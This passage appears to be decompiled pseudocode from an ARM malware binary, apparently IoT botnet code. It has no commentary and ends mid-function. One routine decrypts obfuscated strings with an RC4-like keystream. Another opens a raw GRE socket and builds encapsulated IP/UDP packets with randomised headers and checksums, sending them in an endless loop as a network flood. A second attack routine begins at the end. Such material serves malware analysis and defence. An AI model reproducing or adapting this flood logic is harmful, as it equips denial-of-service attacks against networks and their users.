undefined4 FUN_00039de0(int param_1)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  int iVar4;
  undefined4 *puVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  char *pcVar9;
  uint uVar10;
  int iVar11;
  byte bVar12;
  char cVar13;
  uint uVar14;
  byte *pbVar15;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  iVar4 = DAT_000867ec;
  pcVar9 = (char *)(DAT_000867ec + param_1 * 8 + 6);
  if (*pcVar9 != '\0') {
    FUN_00039a00(auStack_238);
    puVar5 = (undefined4 *)(iVar4 + param_1 * 8);
    pbVar15 = (byte *)*puVar5;
    uVar14 = (uint)*(ushort *)(puVar5 + 1);
    FUN_00036ed0(abStack_128,auStack_238,0x100);
    if (uVar14 != 0) {
      iVar11 = 0;
      bVar12 = 0;
      cVar13 = '\0';
      uVar6 = 1;
      do {
        iVar11 = (iVar11 + 1) % 0x100;
        bVar2 = abStack_128[iVar11];
        bVar12 = bVar2 + bVar12;
        sVar1 = (short)iVar11 + (ushort)bVar12;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar11] = abStack_128[bVar12];
        cVar13 = bVar3 + cVar13;
        abStack_128[bVar12] = bVar2;
        uVar7 = (uVar6 >> 0x1f | uVar6 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar6) {
          uVar7 = uVar6 >> 0x1f | uVar6 << 1;
        }
        uVar6 = uVar7;
        uVar14 = uVar14 - 1;
        uVar7 = abStack_128
                [(uint)abStack_128[(byte)(cVar13 + bVar12)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar6;
        uVar10 = uVar7 & 0xff;
        *pbVar15 = *pbVar15 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar7 << 3) | (byte)(uVar10 >> 5));
        pbVar15 = pbVar15 + 1;
      } while (uVar14 != 0);
    }
    *pcVar9 = '\0';
  }
  uVar8 = FUN_00051c38(*(undefined4 *)(iVar4 + param_1 * 8),&DAT_00014dfa);
  FUN_000398c4(param_1);
  return uVar8;
}


// ---------------------------------------------------------
// Function: FUN_00039f44 @ 00039f44
// ---------------------------------------------------------

int FUN_00039f44(uint param_1,uint param_2,uint param_3,int param_4,uint *param_5)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int extraout_r2;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  int local_30;
  int local_2c;
  
  iVar5 = 0;
  if (param_5 != (uint *)0x0) {
    if (param_4 == 0) {
      if ((param_2 != 0 && param_3 != 0) && (param_1 = param_2, param_2 < param_3)) {
        uVar3 = DAT_00086878 ^ DAT_00086868;
        uVar6 = DAT_0008687c ^ DAT_0008686c;
        DAT_00086878 = uVar3 ^ DAT_00086870 << 0x11;
        uVar7 = DAT_00086870 ^ DAT_00086880;
        uVar4 = DAT_00086874 ^ DAT_00086884;
        DAT_0008687c = uVar6 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
        bVar9 = CARRY4(DAT_00086880,DAT_00086868);
        iVar2 = DAT_00086880 + DAT_00086868;
        iVar1 = DAT_00086884 + DAT_0008686c;
        DAT_00086868 = uVar7 ^ DAT_00086868;
        DAT_0008686c = uVar4 ^ DAT_0008686c;
        DAT_00086870 = uVar3 ^ DAT_00086870;
        DAT_00086874 = uVar6 ^ DAT_00086874;
        DAT_00086880 = uVar4 << 0xd | uVar7 >> 0x13;
        DAT_00086884 = uVar7 << 0xd | uVar4 >> 0x13;
        FUN_00037430(iVar2,iVar1 + (uint)bVar9,(param_3 - param_2) + 1,
                     (uint)(0xfffffffe < param_3 - param_2) - (uint)(param_3 < param_2));
        param_1 = extraout_r2 + param_2;
      }
      *param_5 = param_1;
      iVar1 = thunk_FUN_0005b8cc(param_1);
      if (iVar1 != 0) {
        uVar7 = 0;
        iVar5 = iVar1;
        if (param_1 < 8) {
          if (param_1 != 0) {
LAB_0003a184:
            uVar3 = DAT_00086878 ^ DAT_00086868;
            uVar6 = DAT_00086870 ^ DAT_00086880;
            uVar8 = DAT_0008687c ^ DAT_0008686c;
            DAT_00086878 = uVar3 ^ DAT_00086870 << 0x11;
            uVar4 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar8 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            local_30 = DAT_00086880 + DAT_00086868;
            local_2c = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
            DAT_00086868 = uVar6 ^ DAT_00086868;
            DAT_0008686c = uVar4 ^ DAT_0008686c;
            DAT_00086870 = uVar3 ^ DAT_00086870;
            DAT_00086874 = uVar8 ^ DAT_00086874;
            DAT_00086880 = uVar4 << 0xd | uVar6 >> 0x13;
            DAT_00086884 = uVar6 << 0xd | uVar4 >> 0x13;
            FUN_00036ed0(iVar1 + uVar7,&local_30,param_1 - uVar7);
            return iVar1;
          }
        }
        else {
          do {
            uVar6 = DAT_00086874 ^ DAT_00086884;
            *(int *)(iVar1 + uVar7) = DAT_00086880 + DAT_00086868;
            ((int *)(iVar1 + uVar7))[1] =
                 DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868);
            uVar3 = DAT_0008687c ^ DAT_0008686c;
            DAT_0008687c = uVar3 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar4 = DAT_00086870 ^ DAT_00086880;
            DAT_0008686c = uVar6 ^ DAT_0008686c;
            DAT_00086874 = uVar3 ^ DAT_00086874;
            DAT_00086884 = uVar4 << 0xd | uVar6 >> 0x13;
            DAT_00086880 = uVar6 << 0xd | uVar4 >> 0x13;
            uVar3 = DAT_00086878 ^ DAT_00086868;
            DAT_00086868 = uVar4 ^ DAT_00086868;
            DAT_00086878 = uVar3 ^ DAT_00086870 << 0x11;
            DAT_00086870 = uVar3 ^ DAT_00086870;
            uVar3 = uVar7 + 0x10;
            uVar7 = uVar7 + 8;
          } while (uVar3 <= param_1);
          if (uVar7 < param_1) goto LAB_0003a184;
        }
      }
    }
    else {
      *param_5 = param_1;
      iVar1 = thunk_FUN_0005b8cc(param_1);
      if (iVar1 != 0) {
        FUN_00036ed0(iVar1,param_4,param_1);
        return iVar1;
      }
    }
  }
  return iVar5;
}


// ---------------------------------------------------------
// Function: FUN_0003a238 @ 0003a238
// ---------------------------------------------------------

void FUN_0003a238(int param_1)

{
  short sVar1;
  bool bVar2;
  char cVar3;
  undefined2 uVar4;
  ushort uVar5;
  int iVar6;
  uint uVar7;
  int iVar8;
  undefined2 *puVar9;
  undefined4 uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  int iVar24;
  int iVar25;
  uint uVar26;
  uint uVar27;
  ushort *puVar28;
  char *pcVar29;
  uint uVar30;
  uint uVar31;
  int extraout_r2;
  uint uVar32;
  uint uVar33;
  char *pcVar34;
  uint uVar35;
  ushort *puVar36;
  int iVar37;
  uint *puVar38;
  byte bVar39;
  int iVar40;
  uint uVar41;
  uint uVar42;
  bool bVar43;
  bool bVar44;
  bool bVar45;
  undefined1 auVar46 [16];
  undefined8 uVar47;
  int local_9c;
  uint local_90;
  uint local_74;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  int local_30;
  int local_2c;
  
  iVar6 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  pcVar34 = *(char **)(param_1 + 0x18);
  local_34 = 0;
  if (pcVar34 == (char *)0x0) {
    uVar7 = 0x200;
    local_9c = 0;
    local_90 = 0;
    uVar41 = 0;
    local_74 = 0;
    local_3c = 0;
    bVar2 = false;
  }
  else {
    iVar24 = 0;
    uVar41 = 0;
    local_74 = 0;
    pcVar29 = pcVar34;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar29 == '\0') {
          if (*(undefined2 **)(pcVar34 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_74 = FUN_0005d280(**(undefined2 **)(pcVar34 + iVar24 * 0xc + 4));
            goto LAB_0003a2f8;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_74 = 0;
    }
LAB_0003a2f8:
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003a34c:
      iVar24 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar24 = 0;
      pcVar29 = pcVar34;
      do {
        if (*pcVar29 == '\x01') {
          if (*(undefined2 **)(pcVar34 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            uVar41 = FUN_0005d280(**(undefined2 **)(pcVar34 + iVar24 * 0xc + 4));
            goto LAB_0003a34c;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      uVar41 = 0;
      iVar24 = *(int *)(param_1 + 0x10);
    }
    uVar7 = 0x200;
    if (0 < iVar24) {
      uVar7 = 0x200;
      iVar25 = 0;
      pcVar29 = pcVar34;
      do {
        if (*pcVar29 == '\x02') {
          if (*(undefined2 **)(pcVar34 + iVar25 * 0xc + 4) != (undefined2 *)0x0) {
            uVar7 = FUN_0005d280(**(undefined2 **)(pcVar34 + iVar25 * 0xc + 4));
          }
          break;
        }
        iVar25 = iVar25 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (iVar24 != iVar25);
    }
    iVar24 = 0;
    local_3c = 0;
    local_90 = 0;
    pcVar29 = pcVar34;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar29 == '\x03') {
          if (*(undefined2 **)(pcVar34 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_90 = FUN_0005d280(**(undefined2 **)(pcVar34 + iVar24 * 0xc + 4));
            goto LAB_0003a420;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_90 = 0;
    }
LAB_0003a420:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar24 = 0;
      pcVar29 = pcVar34;
      do {
        if (*pcVar29 == '\x04') {
          if (*(undefined2 **)(pcVar34 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_3c = FUN_0005d280(**(undefined2 **)(pcVar34 + iVar24 * 0xc + 4));
            goto LAB_0003a47c;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_3c = 0;
    }
LAB_0003a47c:
    local_9c = 0;
    bVar2 = false;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003a4d4:
      iVar24 = *(int *)(param_1 + 0x10);
      if (0 < iVar24) goto LAB_0003a508;
LAB_0003a4e4:
      iVar24 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar24 = 0;
      pcVar29 = pcVar34;
      do {
        if (*pcVar29 == '\t') {
          if (*(undefined4 **)(pcVar34 + iVar24 * 0xc + 4) != (undefined4 *)0x0) {
            local_9c = FUN_0005d278(**(undefined4 **)(pcVar34 + iVar24 * 0xc + 4));
            goto LAB_0003a4d4;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_9c = 0;
      iVar24 = *(int *)(param_1 + 0x10);
      if (iVar24 < 1) goto LAB_0003a4e4;
LAB_0003a508:
      iVar25 = 0;
      pcVar29 = pcVar34;
      do {
        if (*pcVar29 == '\x05') {
          if (*(undefined4 **)(pcVar34 + iVar25 * 0xc + 4) != (undefined4 *)0x0) {
            cVar3 = FUN_0005d278(**(undefined4 **)(pcVar34 + iVar25 * 0xc + 4));
            bVar2 = cVar3 == '\0';
            goto LAB_0003a560;
          }
          break;
        }
        iVar25 = iVar25 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (iVar24 != iVar25);
      bVar2 = false;
LAB_0003a560:
      iVar24 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar24) {
      iVar25 = 0;
      pcVar29 = pcVar34;
      do {
        if (*pcVar29 == '\x06') {
          iVar24 = 0;
          iVar37 = *(int *)(pcVar34 + iVar25 * 0xc + 4);
          uVar32 = *(uint *)(pcVar34 + iVar25 * 0xc + 8);
          if (!bVar2) goto LAB_0003a5f8;
          goto LAB_0003a5cc;
        }
        iVar25 = iVar25 + 1;
        pcVar29 = pcVar29 + 0xc;
      } while (iVar24 != iVar25);
    }
    iVar37 = 0;
    uVar32 = 0;
    if (bVar2) {
LAB_0003a5cc:
      uVar26 = uVar32;
      if (iVar37 == 0) {
        uVar26 = uVar7;
      }
      iVar24 = FUN_00039f44(uVar26 & 0xffff,local_90,local_3c,iVar37,&local_34);
      goto LAB_0003a5f8;
    }
  }
  iVar37 = 0;
  uVar32 = 0;
  iVar24 = 0;
LAB_0003a5f8:
  iVar25 = FUN_0005d44c(2,3,0x2f);
  if (iVar25 != -1) {
    local_38 = 1;
    iVar8 = FUN_0005d34c(iVar25,0,3,&local_38,4);
    if (iVar8 != -1) {
      iVar8 = *(int *)(param_1 + 0xc);
      if (0 < iVar8) {
        uVar26 = uVar32;
        if (iVar37 == 0) {
          uVar26 = uVar7;
        }
        iVar40 = 0;
        do {
          puVar9 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar6 + iVar40 * 4) = puVar9;
          FUN_00061140(puVar9 + 1,0,0x5e4);
          puVar9[4] = 0x2f40;
          *puVar9 = 0x45;
          uVar10 = FUN_00051bac();
          *(undefined4 *)(puVar9 + 6) = uVar10;
          puVar9[10] = 0;
          uVar4 = FUN_0005d1a8(0x800);
          puVar9[0xb] = uVar4;
          puVar9[0x10] = 0x1140;
          puVar9[0xc] = 0x45;
          uVar4 = FUN_0005d1a8(0x4000);
          puVar9[0xf] = uVar4;
          if (bVar2) {
            iVar24 = FUN_00039f44(uVar26 & 0xffff,local_90,local_3c,iVar37,&local_34);
            FUN_00036ed0(puVar9 + 0x1a,iVar24,local_34);
          }
          iVar40 = iVar40 + 1;
          iVar8 = *(int *)(param_1 + 0xc);
        } while (iVar40 < iVar8);
      }
      if (iVar37 == 0) {
        uVar32 = uVar7;
      }
      uVar32 = uVar32 & 0xffff;
      uVar7 = local_90;
      if (local_3c == 0) {
        uVar7 = uVar32;
      }
      if (local_90 == 0) {
        uVar7 = uVar32;
      }
      bVar43 = local_3c < local_90;
      uVar26 = local_3c - local_90;
      bVar44 = local_90 < local_3c;
      do {
        if (0 < iVar8) {
          iVar40 = 0;
          do {
            puVar38 = (uint *)(*(int *)(param_1 + 0x14) + iVar40 * 0x18);
            if ((char)puVar38[1] != ' ') {
              bVar39 = 0x20 - (char)puVar38[1];
              uVar11 = FUN_0005d1a0(-1 << (uint)bVar39);
              uVar35 = DAT_00086870 ^ DAT_00086880;
              uVar33 = DAT_00086874 ^ DAT_00086884;
              uVar30 = DAT_00086878 ^ DAT_00086868;
              DAT_00086878 = uVar30 ^ DAT_00086870 << 0x11;
              uVar27 = DAT_0008687c ^ DAT_0008686c;
              DAT_00086884 = uVar35 << 0xd | uVar33 >> 0x13;
              DAT_0008687c = uVar27 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              uVar31 = puVar38[3];
              uVar12 = DAT_00086880 + DAT_00086868;
              DAT_00086868 = uVar35 ^ DAT_00086868;
              DAT_0008686c = uVar33 ^ DAT_0008686c;
              DAT_00086870 = uVar30 ^ DAT_00086870;
              DAT_00086874 = uVar27 ^ DAT_00086874;
              DAT_00086880 = uVar33 << 0xd | uVar35 >> 0x13;
              uVar12 = FUN_0005d1a0(uVar12 & ~(-1 << (uint)bVar39));
              uVar12 = uVar12 | uVar31 & uVar11;
              puVar38[3] = uVar12;
              *puVar38 = uVar12;
            }
            puVar9 = *(undefined2 **)(iVar6 + iVar40 * 4);
            if (!bVar2) {
              if (iVar37 == 0) {
                uVar11 = uVar7;
                if (local_90 != 0 && bVar44) {
                  uVar30 = DAT_0008687c ^ DAT_0008686c;
                  uVar12 = DAT_00086878 ^ DAT_00086868;
                  DAT_00086878 = uVar12 ^ DAT_00086870 << 0x11;
                  uVar27 = DAT_00086870 ^ DAT_00086880;
                  bVar45 = CARRY4(DAT_00086880,DAT_00086868);
                  iVar8 = DAT_00086880 + DAT_00086868;
                  uVar11 = DAT_00086874 ^ DAT_00086884;
                  DAT_0008687c = uVar30 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  DAT_00086880 = uVar11 << 0xd | uVar27 >> 0x13;
                  iVar24 = DAT_00086884 + DAT_0008686c;
                  DAT_00086884 = uVar27 << 0xd | uVar11 >> 0x13;
                  DAT_00086868 = uVar27 ^ DAT_00086868;
                  DAT_0008686c = uVar11 ^ DAT_0008686c;
                  DAT_00086870 = uVar12 ^ DAT_00086870;
                  DAT_00086874 = uVar30 ^ DAT_00086874;
                  FUN_00037430(iVar8,iVar24 + (uint)bVar45,uVar26 + 1,
                               (uint)(0xfffffffe < uVar26) - (uint)bVar43);
                  uVar11 = extraout_r2 + local_90;
                }
                local_34 = uVar11;
                iVar24 = thunk_FUN_0005b8cc(uVar11);
                if (iVar24 == 0) goto LAB_0003ab84;
                uVar27 = 0;
                uVar12 = DAT_00086868;
                if (uVar11 < 8) {
                  if (uVar11 != 0) {
LAB_0003aacc:
                    uVar12 = DAT_00086878 ^ DAT_00086868;
                    uVar30 = DAT_0008687c ^ DAT_0008686c;
                    DAT_00086878 = uVar12 ^ DAT_00086870 << 0x11;
                    uVar31 = DAT_00086870 ^ DAT_00086880;
                    DAT_0008687c = uVar30 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                    uVar33 = DAT_00086874 ^ DAT_00086884;
                    local_30 = DAT_00086880 + DAT_00086868;
                    local_2c = DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,DAT_00086868)
                    ;
                    DAT_00086868 = uVar31 ^ DAT_00086868;
                    DAT_0008686c = uVar33 ^ DAT_0008686c;
                    DAT_00086870 = uVar12 ^ DAT_00086870;
                    DAT_00086874 = uVar30 ^ DAT_00086874;
                    DAT_00086880 = uVar33 << 0xd | uVar31 >> 0x13;
                    DAT_00086884 = uVar31 << 0xd | uVar33 >> 0x13;
                    FUN_00036ed0(iVar24 + uVar27,&local_30,uVar11 - uVar27);
                  }
                }
                else {
                  do {
                    *(int *)(iVar24 + uVar27) = DAT_00086880 + uVar12;
                    uVar31 = DAT_0008687c ^ DAT_0008686c;
                    ((int *)(iVar24 + uVar27))[1] =
                         DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,uVar12);
                    DAT_0008687c = uVar31 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                    uVar30 = DAT_00086870 ^ DAT_00086880;
                    uVar33 = DAT_00086874 ^ DAT_00086884;
                    DAT_00086874 = uVar31 ^ DAT_00086874;
                    DAT_00086884 = uVar30 << 0xd | uVar33 >> 0x13;
                    DAT_00086880 = uVar33 << 0xd | uVar30 >> 0x13;
                    DAT_00086868 = uVar30 ^ uVar12;
                    uVar12 = DAT_00086878 ^ uVar12;
                    DAT_0008686c = uVar33 ^ DAT_0008686c;
                    DAT_00086878 = uVar12 ^ DAT_00086870 << 0x11;
                    DAT_00086870 = uVar12 ^ DAT_00086870;
                    uVar30 = uVar27 + 0x10;
                    uVar27 = uVar27 + 8;
                    uVar12 = DAT_00086868;
                  } while (uVar30 <= uVar11);
                  if (uVar27 < uVar11) goto LAB_0003aacc;
                }
              }
              else {
                local_34 = uVar32;
                iVar24 = thunk_FUN_0005b8cc(uVar32);
                if (iVar24 != 0) {
                  FUN_00036ed0(iVar24,iVar37,uVar32);
                  goto LAB_0003ab88;
                }
LAB_0003ab84:
                iVar24 = 0;
              }
LAB_0003ab88:
              FUN_00036ed0(puVar9 + 0x1a,iVar24,local_34);
            }
            *(uint *)(puVar9 + 8) = *puVar38;
            puVar36 = puVar9 + 0x16;
            sVar1 = (short)DAT_00086880 + (short)DAT_00086868;
            puVar9[2] = sVar1;
            puVar9[0xe] = 999 - sVar1;
            uVar11 = DAT_00086870 ^ DAT_00086880;
            uVar42 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
            uVar31 = DAT_00086874 ^ DAT_00086884;
            uVar30 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            uVar35 = uVar31 << 0xd | uVar11 >> 0x13;
            local_64 = uVar30 ^ (uVar11 << 0xd | uVar31 >> 0x13);
            uVar27 = uVar42 ^ uVar35;
            uVar12 = local_64 << 0xd | uVar27 >> 0x13;
            uVar33 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf) ^
                     uVar31 ^ DAT_0008686c;
            local_3c = uVar33 ^ (uVar30 << 0x11 | uVar42 >> 0xf);
            uVar33 = uVar33 ^ uVar30;
            local_60 = uVar27 << 0xd | local_64 >> 0x13;
            local_64 = local_64 ^ uVar31 ^ DAT_0008686c;
            uVar11 = uVar11 ^ DAT_00086868;
            uVar27 = uVar27 ^ uVar11;
            uVar30 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11 ^ uVar11;
            uVar35 = uVar35 + uVar11;
            uVar31 = 0x3ff - uVar35;
            DAT_00086884 = local_60;
            *(uint *)(puVar9 + 0x12) = uVar35;
            local_68 = uVar30 ^ uVar42 << 0x11;
            uVar30 = uVar30 ^ uVar42;
            *(uint *)(puVar9 + 0x14) = uVar31;
            uVar11 = uVar41;
            if (uVar41 == 0) {
              local_60 = uVar33 ^ local_60;
              uVar42 = uVar30 ^ uVar12;
              uVar11 = local_3c ^ local_64;
              DAT_00086884 = uVar42 << 0xd | local_60 >> 0x13;
              local_64 = local_60 ^ local_64;
              uVar13 = local_68 ^ uVar27;
              local_3c = uVar11 ^ (uVar33 << 0x11 | uVar30 >> 0xf);
              uVar33 = uVar11 ^ uVar33;
              local_68 = uVar13 ^ uVar30 << 0x11;
              uVar11 = uVar12 + uVar27 & 0xffff;
              uVar12 = local_60 << 0xd | uVar42 >> 0x13;
              uVar27 = uVar42 ^ uVar27;
              uVar30 = uVar13 ^ uVar30;
              local_60 = DAT_00086884;
            }
            DAT_00086868 = uVar27;
            DAT_0008686c = local_64;
            DAT_00086870 = uVar30;
            DAT_00086874 = uVar33;
            DAT_00086878 = local_68;
            DAT_0008687c = local_3c;
            DAT_00086880 = uVar12;
            uVar5 = FUN_0005d1a8(uVar11);
            *puVar36 = uVar5;
            uVar11 = local_74;
            if (local_74 == 0) {
              uVar11 = uVar30 ^ uVar12;
              DAT_00086878 = local_68 ^ uVar27 ^ uVar30 << 0x11;
              DAT_00086870 = local_68 ^ uVar27 ^ uVar30;
              DAT_00086868 = uVar11 ^ uVar27;
              DAT_0008687c = local_3c ^ local_64 ^ (uVar33 << 0x11 | uVar30 >> 0xf);
              DAT_00086874 = local_3c ^ local_64 ^ uVar33;
              uVar33 = uVar33 ^ local_60;
              DAT_0008686c = uVar33 ^ local_64;
              DAT_00086884 = uVar11 << 0xd | uVar33 >> 0x13;
              DAT_00086880 = uVar33 << 0xd | uVar11 >> 0x13;
              uVar11 = uVar12 + uVar27 & 0xffff;
            }
            uVar4 = FUN_0005d1a8(uVar11);
            uVar11 = local_34;
            puVar9[0x17] = uVar4;
            uVar12 = local_34 + 8;
            iVar8 = FUN_0005d1a8(uVar12 & 0xffff);
            puVar9[0x18] = (short)iVar8;
            uVar4 = FUN_0005d1a8(uVar11 + 0x1c & 0xffff);
            puVar9[0xd] = uVar4;
            uVar10 = FUN_0005d1a8(uVar11 + 0x34 & 0xffff);
            puVar9[5] = 0;
            puVar9[1] = (short)uVar10;
            iVar14 = FUN_0005d280(*puVar9);
            iVar15 = FUN_0005d280(puVar9[1]);
            iVar16 = FUN_0005d280(puVar9[2]);
            iVar17 = FUN_0005d280(puVar9[3]);
            iVar18 = FUN_0005d280(puVar9[4]);
            iVar19 = FUN_0005d280(puVar9[5]);
            iVar20 = FUN_0005d280(puVar9[6]);
            iVar21 = FUN_0005d280(puVar9[7]);
            iVar22 = FUN_0005d280(puVar9[8]);
            iVar23 = FUN_0005d280(puVar9[9]);
            uVar27 = iVar14 + iVar15 + iVar16 + iVar17 + iVar18 + iVar19 + iVar20 + iVar21 + iVar22
                     + iVar23;
            if (0xffff < uVar27) {
              do {
                uVar27 = (uVar27 >> 0x10) + (uVar27 & 0xffff);
              } while (uVar27 >> 0x10 != 0);
            }
            puVar9[0x11] = 0;
            puVar9[5] = ~(ushort)uVar27;
            iVar14 = FUN_0005d280(puVar9[0xc]);
            iVar15 = FUN_0005d280(puVar9[0xd]);
            iVar16 = FUN_0005d280(puVar9[0xe]);
            iVar17 = FUN_0005d280(puVar9[0xf]);
            iVar18 = FUN_0005d280(puVar9[0x10]);
            iVar19 = FUN_0005d280(puVar9[0x11]);
            iVar20 = FUN_0005d280(puVar9[0x12]);
            iVar21 = FUN_0005d280(puVar9[0x13]);
            iVar22 = FUN_0005d280(puVar9[0x14]);
            iVar23 = FUN_0005d280(puVar9[0x15]);
            uVar27 = iVar14 + iVar15 + iVar16 + iVar17 + iVar18 + iVar19 + iVar20 + iVar21 + iVar22
                     + iVar23;
            if (0xffff < uVar27) {
              do {
                uVar27 = (uVar27 >> 0x10) + (uVar27 & 0xffff);
              } while (uVar27 >> 0x10 != 0);
            }
            iVar14 = 0;
            puVar9[0x19] = 0;
            puVar9[0x11] = ~(ushort)uVar27;
            uVar27 = uVar12;
            if (1 < (int)uVar12) {
              puVar28 = puVar36;
              if (uVar11 < 0xfffffffa) {
                auVar46 = ZEXT816(0);
                uVar30 = (uVar11 + 6 >> 1) + 1;
                uVar33 = uVar30 & 0xfffffffc;
                uVar12 = uVar12 + uVar33 * -2;
                uVar11 = uVar33;
                do {
                  uVar47 = *(undefined8 *)puVar28;
                  puVar28 = puVar28 + 4;
                  uVar11 = uVar11 - 4;
                  auVar46 = VectorAdd(auVar46,uVar47,2,1);
                } while (uVar11 != 0);
                uVar47 = VectorAdd(auVar46._0_8_,auVar46._8_8_,4);
                puVar36 = puVar36 + uVar33;
                iVar14 = (int)uVar47 + (int)((ulonglong)uVar47 >> 0x20);
                puVar28 = puVar36;
                uVar27 = uVar12;
                if (uVar30 == uVar33) goto LAB_0003b084;
              }
              do {
                puVar36 = puVar28 + 1;
                uVar27 = uVar12 - 2;
                iVar14 = iVar14 + (uint)*puVar28;
                bVar45 = 3 < uVar12;
                uVar12 = uVar27;
                puVar28 = puVar36;
              } while (bVar45);
            }
LAB_0003b084:
            if (uVar27 == 1) {
              iVar14 = iVar14 + (uint)(byte)*puVar36;
            }
            iVar15 = FUN_0005d1a8(*(undefined1 *)((int)puVar9 + 0x21));
            uVar11 = iVar8 + (uVar35 >> 0x10) + (uVar35 & 0xffff) + (uVar31 >> 0x10) +
                     (uVar31 & 0xffff) + iVar14 + iVar15;
            if (0xffff < uVar11) {
              do {
                uVar11 = (uVar11 >> 0x10) + (uVar11 & 0xffff);
              } while (uVar11 >> 0x10 != 0);
            }
            puVar9[0x19] = ~(ushort)uVar11;
            uVar10 = FUN_0005d280(uVar10);
            FUN_0005d31c(iVar25,puVar9,uVar10,0x4000,puVar38 + 2,0x10);
            if (!bVar2) {
              thunk_FUN_0005ae1c(iVar24);
              iVar24 = 0;
            }
            iVar8 = *(int *)(param_1 + 0xc);
            iVar40 = iVar40 + 1;
          } while (iVar40 < iVar8);
        }
        if (local_9c != 0) {
          FUN_000630b0();
          iVar8 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar25);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003b15c @ 0003b15c
// ---------------------------------------------------------

void FUN_0003b15c(int param_1)

{
  bool bVar1;
  byte *pbVar2;
  char cVar3;
  undefined2 uVar4;
  int iVar5;
  undefined1 *puVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  uint uVar17;
  undefined4 uVar18;
  uint uVar19;
  char *pcVar20;
  uint uVar21;
  int extraout_r2;
  uint uVar22;
  uint uVar23;
  char *pcVar24;
  uint uVar25;
  uint uVar26;
  uint *puVar27;
  uint uVar28;
  uint uVar29;
  uint uVar30;
  uint uVar31;
  uint uVar32;
  byte bVar33;
  uint uVar34;
  int iVar35;
  uint uVar36;
  uint uVar37;
  int iVar38;
  undefined2 *puVar39;
  uint uVar40;
  bool bVar41;
  uint local_80;
  int local_6c;
  int local_44;
  undefined4 local_38;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar24 = *(char **)(param_1 + 0x18);
  local_34 = 0;
  if (pcVar24 == (char *)0x0) {
    local_6c = 0;
    uVar34 = 0x20;
    uVar28 = 0;
    uVar31 = 0;
    local_80 = 0;
    local_44 = 0;
    bVar1 = false;
  }
  else {
    uVar34 = 0x20;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar15 = 0;
      pcVar20 = pcVar24;
      do {
        if (*pcVar20 == '\x02') {
          if (*(undefined2 **)(pcVar24 + iVar15 * 0xc + 4) != (undefined2 *)0x0) {
            uVar34 = FUN_0005d280(**(undefined2 **)(pcVar24 + iVar15 * 0xc + 4));
          }
          break;
        }
